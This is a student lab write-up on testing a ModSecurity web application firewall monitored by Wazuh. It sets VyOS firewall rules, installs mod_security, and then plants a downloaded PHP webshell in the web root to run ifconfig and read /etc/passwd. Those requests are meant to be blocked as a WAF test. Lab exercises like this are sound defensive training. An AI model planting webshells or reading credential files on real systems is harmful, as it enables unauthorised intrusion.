# Lab 5.1 Wazuh WAF

### Adding prerequisite firewall rules

- Head to vyos and set the following rules on the firewall

- WAN-to-DMZ
- Make sure WAN-to-DMZ has a return rule 1 setup. If not, type these commands
```
set firewall name WAN-to-DMZ rule 1 action accept
set firewall name WAN-to-DMZ rule 1 state established enable
commit
save
```
- Once we've setup the return rule, setup DMZ-to-WAN rule 999 with the following commands:
```
set firewall name DMZ-to-WAN rule 999 action accept
set firewall name DMZ-to-WAN rule 999 source address 172.16.50.3
```
### Adding mod_security

- Head onto web01 and copy this command onto the VM
```
sudo yum install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y
```
- Check that its installed with these commands:
```
systemctl restart httpd
sudo httpd -M | grep security2
cd /etc/httpd/logs
sudo cat error_log | grep ModSecurity 
```
- If everything works as intended, navigate to RW01 (you should've been doing all of this on MGMT01)
- Open terminal and type these commands:
```
hostname
curl http://172.16.50.3
```
- Once those display correctly, go back to web01 (or your ssh session on MGMT)
- Type these commands:
```
cd /var/www/html
yum install wget -y
wget https://gist.githubusercontent.com/joswr1ght/22f40787de19d80d110b37fb79ac3985/raw/50008b4501ccb7f804a61bc2e1a3d1df1cb403c4/easy-simple-php-webshell.php
cp easy-simple-php-webshell.php shell.php
rm easy-simple-php-webshell.php (Then accept it)
systemctl restart httpd
```
- I did the ending part to make the shell.php easier to type into a url
- Go back to RW01 to access web01, and type in this URL to get ifconfig details
```
http://172.16.50.3/shell.php?cmd=%2Fsbin%2Fifconfig
```
- Type this command to try to get the /etc/passwd file
```
http://172.16.50.3/shell.php?cmd=cat%20%2Fetc%2Fpasswd
```
- This command should be denied in Wazuh, you can type this command to look for the error IN web01, or just look at the Wazuh admin panel:
```
(On web01) 
cd etc/httpd/logs
cat error_log | grep 403
```
- You should see the error either way you choose to. 

